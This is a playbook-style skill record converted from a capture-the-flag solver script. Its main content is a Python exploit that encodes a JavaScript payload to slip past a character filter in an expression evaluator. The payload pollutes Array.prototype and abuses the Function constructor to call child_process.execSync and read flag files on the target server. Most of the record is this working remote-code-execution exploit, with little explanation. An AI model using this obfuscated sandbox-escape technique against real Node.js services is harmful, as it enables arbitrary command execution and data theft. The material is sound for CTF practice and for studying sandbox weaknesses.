---
id: script-solver-0726ba
name: solver
description: # [ ].__proto__.source = "**" # [ ].__proto__.flags = func_body # [ ].__proto__.toString = / /.toString
category: misc
triggers: [solver, miscellaneous]
tools: []
artifacts: [.log]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-9c467f4919a2
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-9c467f4919a2.json` (`TECH-171843B726DFC5FE`)
**Source validation:** `imported`

## When to use

- solver
- miscellaneous

## Steps

### 1. Review the documented script

# [ ].__proto__.source = "**" # [ ].__proto__.flags = func_body # [ ].__proto__.toString = / /.toString

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

`````python
import httpx
import os

BASE_URL = os.environ["WEB_BASE_URL"]

def make_str(xs: str) -> str:
    ys = []
    for x in xs:
        if x == "(":
            ys.append(f'[][{make_str("toString")}][{make_str("toString")}]``[9+8]')
        elif x == ")":
            ys.append(f'[][{make_str("toString")}][{make_str("toString")}]``[9+9]')
        else:
            ys.append(f'"{x}"[1]')
    return "+".join(ys)

command = "cat /flag-*.txt"

func_body = f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"

lines = [
    # [ ].__proto__.source = "**"
    f'[][{make_str("__proto__")}][{make_str("source")}] = {make_str("**")}',

    # [ ].__proto__.flags = func_body
    f'[][{make_str("__proto__")}][{make_str("flags")}] = {make_str(func_body)}',

    # [ ].__proto__.toString = / /.toString
    f'[][{make_str("__proto__")}][{make_str("toString")}] = //[{make_str("toString")}]',

    # -> [].toString() === `/**/${func_body}`

    # Function` `` `
    f'[][{make_str("constructor")}][{make_str("constructor")}]````',
]
expr = ";".join(lines)

res = httpx.post(
    BASE_URL,
    json={
        "expr": expr,
    },
)
print(res.text)
`````

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`BASE_URL`, `WEB_BASE_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
